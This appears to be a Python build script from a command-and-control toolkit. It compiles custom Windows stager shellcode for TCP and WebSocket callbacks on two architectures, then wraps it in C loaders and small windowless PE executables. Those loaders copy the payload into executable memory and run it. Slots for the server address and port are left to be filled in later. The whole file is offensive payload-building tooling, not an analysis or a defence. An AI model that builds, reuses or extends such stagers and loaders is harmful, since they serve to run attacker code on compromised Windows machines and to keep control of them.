#!/usr/bin/env python3
r"""构建 Windows 自研 Shellcode 与 Stage 内存执行模板（在 130 上执行，需 nasm、mingw-w64）。

产出：
  shellcode/{tcp,ws}_windows_{amd64,i386}.bin      纯 PIC 内存跳转 stager（8B 占位 + BE 端口占位唯一）
  shellcode/{tcp,ws}_windows_{amd64,i386}.raw.txt  .bin 的 hex 文本
  shellcode/{tcp,ws}_windows_{amd64,i386}.c        VirtualAlloc+memcpy+call C 包装（含 \xHH 串）
  stage/{tcp,ws}_windows_{amd64,i386}.exe          内嵌上述 .bin 的小型 GUI PE（服务端填 Stage 占位后原样执行 .bin）

自动枚举 EXTRA_PAD（0..255 个放在函数 ret 后不可达区的零字节），直到全部占位模式在三种格式及
对应 Stage exe 中均恰好出现一次，彻底规避指令编码偶然碰撞。
"""
import argparse
import os
import subprocess
import sys

PATS = [bytes([k]) * 4 for k in (1, 9, 3, 4, 5, 6, 7, 8)]
PORT = b"\xd9\x03"

C_SC_TMPL = '''#include <stdio.h>
#include <string.h>
#include "Windows.h"

unsigned char shellcode[] = "{data}";

void main()
{{
    LPVOID Memory = VirtualAlloc(NULL, sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    memcpy(Memory, shellcode, sizeof(shellcode));
    ((void(*)())Memory)();
}}
'''

STAGE_WRAP = '''#include <windows.h>
#include <string.h>
static unsigned char sc_code[] = {%s};
void mainCRTStartup(void) {
    void *p = VirtualAlloc(NULL, sizeof(sc_code), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (p) {
        memcpy(p, sc_code, sizeof(sc_code));
        ((void (*)(void))p)();
    }
    ExitProcess(0);
}
'''


def raw_unique(b: bytes) -> bool:
    return all(b.count(p) == 1 for p in PATS) and b.count(PORT) == 1


def c_text_and_check(b: bytes):
    esc = "".join("\\x%02x" % x for x in b)
    ok = all(esc.count("".join("\\x%02x" % x for x in p)) == 1 for p in PATS) and esc.count("\\xd9\\x03") == 1
    return esc, ok


def raw_text_and_check(b: bytes):
    hx = b.hex()
    ok = all(hx.count(p.hex()) == 1 for p in PATS) and hx.count("d903") == 1
    return hx, ok


def build_one(repo_shellcode: str, work: str, build_work: str, mode: str, arch: str):
    plat = "w64" if arch == "amd64" else "w32"
    asm_src = os.path.join(repo_shellcode, "sc64.asm" if arch == "amd64" else "sc32.asm")
    entry = "mainCRTStartup" if arch == "amd64" else "_mainCRTStartup"
    cc = "x86_64-w64-mingw32-gcc" if arch == "amd64" else "i686-w64-mingw32-gcc"

    bin_name = f"{mode}_windows_{arch}.bin"
    bin_out = os.path.join(work, "shellcode", bin_name)
    os.makedirs(os.path.dirname(bin_out), exist_ok=True)
    os.makedirs(os.path.join(work, "stage"), exist_ok=True)
    os.makedirs(build_work, exist_ok=True)

    for pad in range(256):
        cmd = ["nasm", "-f", "bin", "-DPLAT=" + plat, "-DEXTRA_PAD=" + str(pad)]
        if mode == "ws":
            cmd.append("-DWS")
        cmd += ["-o", bin_out, asm_src]
        subprocess.run(cmd, check=True)
        b = open(bin_out, "rb").read()

        if not raw_unique(b):
            continue
        esc, ok_c = c_text_and_check(b)
        hx, ok_raw = raw_text_and_check(b)
        if not (ok_c and ok_raw):
            continue

        # 无 CRT 的极小 C 包装：编译器处理 dllimport 符号修饰，只导入 VirtualAlloc 与 ExitProcess
        sc_arr = ",".join("0x%02x" % x for x in b)
        cwrap = os.path.join(build_work, f"stage_wrap_{mode}_{arch}.c")
        with open(cwrap, "w") as f:
            f.write(STAGE_WRAP % sc_arr)
        stage_out = os.path.join(work, "stage", f"{mode}_windows_{arch}.exe")
        subprocess.run([
            cc, "-Os", "-s", "-nostdlib", "-fno-ident", "-fno-stack-protector",
            f"-Wl,-e,{entry}", "-Wl,--subsystem,windows",
            "-Wl,--build-id=none", "-o", stage_out, cwrap, "-lkernel32",
        ], check=True)
        sb = open(stage_out, "rb").read()
        if not raw_unique(sb):
            continue

        # 全部唯一，落盘 .raw.txt 与 .c 并返回
        with open(os.path.join(work, "shellcode", f"{mode}_windows_{arch}.raw.txt"), "w") as f:
            f.write(hx)
        with open(os.path.join(work, "shellcode", f"{mode}_windows_{arch}.c"), "w") as f:
            f.write(C_SC_TMPL.format(data=esc))
        return pad, len(b), len(sb)

    raise RuntimeError(f"failed to find non-colliding padding for {bin_name} within 256 attempts")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out", help="输出根目录（其下只生成 shellcode/ 与 stage/）")
    ap.add_argument("--work", default="", help="中间编译临时目录（默认系统临时目录）")
    args = ap.parse_args()
    import tempfile
    here = os.path.dirname(os.path.abspath(__file__))
    bw = args.work or tempfile.mkdtemp(prefix="vs_sc_build_")
    for mode in ("tcp", "ws"):
        for arch in ("amd64", "i386"):
            pad, blen, slen = build_one(here, args.out, bw, mode, arch)
            print(f"OK {mode}_windows_{arch}: pad={pad} bin={blen}B stage_exe={slen}B placeholders=1 each")


if __name__ == "__main__":
    main()
